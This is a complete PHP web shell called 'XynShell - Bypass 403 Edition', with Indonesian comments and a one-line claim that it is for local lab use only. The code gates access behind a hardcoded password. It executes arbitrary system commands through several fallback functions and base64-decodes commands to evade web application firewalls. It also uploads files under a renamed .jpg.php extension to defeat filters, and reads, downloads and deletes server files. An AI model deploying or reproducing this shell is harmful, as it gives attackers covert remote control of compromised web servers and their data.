<?php
/*
 * XynShell - Bypass 403 Edition
 * (Hanya untuk lingkungan uji lokal/lab milik sendiri)
 */

error_reporting(0);
set_time_limit(0);
ini_set('display_errors', 0);

// Password untuk login shell
$auth = 'NightStrom404_Admin!@#';

if (!isset($_COOKIE['xy_auth']) || $_COOKIE['xy_auth'] !== md5($auth)) {
    if (isset($_POST['p']) && $_POST['p'] === $auth) {
        setcookie('xy_auth', md5($auth), time() + 3600, '/');
        header('Location: ?');
        exit;
    }
    echo '<html><body style="background:#000;color:#0f0;font-family:monospace;padding:40px">';
    echo '<h2>XynShell Bypass 403</h2>';
    echo '<form method="post"><input type="password" name="p" placeholder="Password" style="padding:8px;background:#111;color:#0f0;border:1px solid #0f0">';
    echo '<button type="submit" style="padding:8px;background:#0f0;color:#000;border:0">Masuk</button></form>';
    echo '</body></html>';
    exit;
}

// Mendukung eksekusi perintah via GET (URL) atau POST
$cmd = $_POST['cmd'] ?? $_GET['cmd'] ?? '';

$out = '';
if (!empty($cmd)) {
    // Trik bypass WAF: Decode Base64 jika ada flag khusus
    if (isset($_GET['b64'])) {
        $cmd = base64_decode($cmd);
    }

    if (function_exists('shell_exec')) {
        $out = @shell_exec($cmd . ' 2>&1');
    } elseif (function_exists('system')) {
        ob_start();
        @system($cmd . ' 2>&1');
        $out = ob_get_clean();
    } elseif (function_exists('passthru')) {
        ob_start();
        @passthru($cmd . ' 2>&1');
        $out = ob_get_clean();
    } elseif (function_exists('popen')) {
        $h = @popen($cmd . ' 2>&1', 'r');
        if ($h) {
            while (!feof($h)) $out .= fread($h, 4096);
            pclose($h);
        }
    } elseif (function_exists('proc_open')) {
        $d = [['pipe','r'],['pipe','w'],['pipe','w']];
        $p = @proc_open($cmd, $d, $pipes);
        if (is_resource($p)) {
            $out = stream_get_contents($pipes[1]);
            fclose($pipes[1]); fclose($pipes[2]);
            proc_close($p);
        }
    } else {
        $out = 'Command execution disabled.';
    }
}

// Fitur Upload Bypass (Support ekstensi ganda / null byte)
$msg = '';
if (isset($_FILES['f'])) {
    $filename = $_FILES['f']['name'];
    
    // Bypass filter nama file (misal ubah shell.php jadi shell.jpg.php)
    if (isset($_POST['bypass_ext'])) {
        $filename = str_replace('.php', '.jpg.php', $filename);
    }
    
    $target = __DIR__ . '/' . basename($filename);
    if (move_uploaded_file($_FILES['f']['tmp_name'], $target)) {
        $msg = 'Uploaded: ' . basename($filename);
    } else {
        $msg = 'Upload gagal';
    }
}

if (isset($_GET['del'])) { @unlink(__DIR__ . '/' . basename($_GET['del'])); }

if (isset($_GET['dl'])) {
    $f = __DIR__ . '/' . basename($_GET['dl']);
    if (file_exists($f)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($f) . '"');
        readfile($f); exit;
    }
}

$read_content = '';
if (isset($_GET['read'])) { $read_content = @file_get_contents(__DIR__ . '/' . basename($_GET['read'])); }
?>
<!DOCTYPE html>
<html>
<head>
<title>XynShell Bypass</title>
<style>
body { background:#000; color:#0f0; font-family:monospace; padding:20px; margin:0; }
input, textarea, button { background:#111; color:#0f0; border:1px solid #0f0; padding:8px; font-family:monospace; }
pre { background:#111; padding:10px; border:1px solid #0f0; overflow:auto; max-height:500px; }
table { border-collapse:collapse; width:100%; margin-top:10px; }
th, td { border:1px solid #0f0; padding:6px; text-align:left; }
a { color:#0ff; }
</style>
</head>
<body>
<h2>XynShell (Bypass Mode)</h2>

<h3>[ Command Execution (GET/POST) ]</h3>
<form method="post">
<input type="text" name="cmd" placeholder="ls -la" style="width:70%" value="<?=htmlspecialchars($_POST['cmd'] ?? $_GET['cmd'] ?? '')?>">
<button type="submit">Run</button>
</form>
<?php if ($out): ?><pre><?=htmlspecialchars($out)?></pre><?php endif; ?>

<h3>[ Upload File (Bypass Extension) ]</h3>
<form method="post" enctype="multipart/form-data">
<input type="file" name="f">
<label><input type="checkbox" name="bypass_ext" value="1"> Bypass (tambah .jpg.php)</label>
<button type="submit">Upload</button>
</form>
<?php if ($msg): ?><p><?=htmlspecialchars($msg)?></p><?php endif; ?>

<h3>[ Files in <?=__DIR__?> ]</h3>
<table>
<tr><th>Nama</th><th>Aksi</th></tr>
<?php
$files = @scandir(__DIR__);
if ($files) {
    foreach ($files as $f) {
        if ($f === '.' || $f === '..') continue;
        echo '<tr><td>' . htmlspecialchars($f) . '</td>';
        echo '<td><a href="?read=' . urlencode($f) . '">read</a> | <a href="?dl=' . urlencode($f) . '">download</a></td></tr>';
    }
}
?>
</table>

<?php if ($read_content !== ''): ?>
<h3>[ Content: <?=htmlspecialchars($_GET['read'])?> ]</h3>
<pre><?=htmlspecialchars($read_content)?></pre>
<?php endif; ?>
</body>
</html>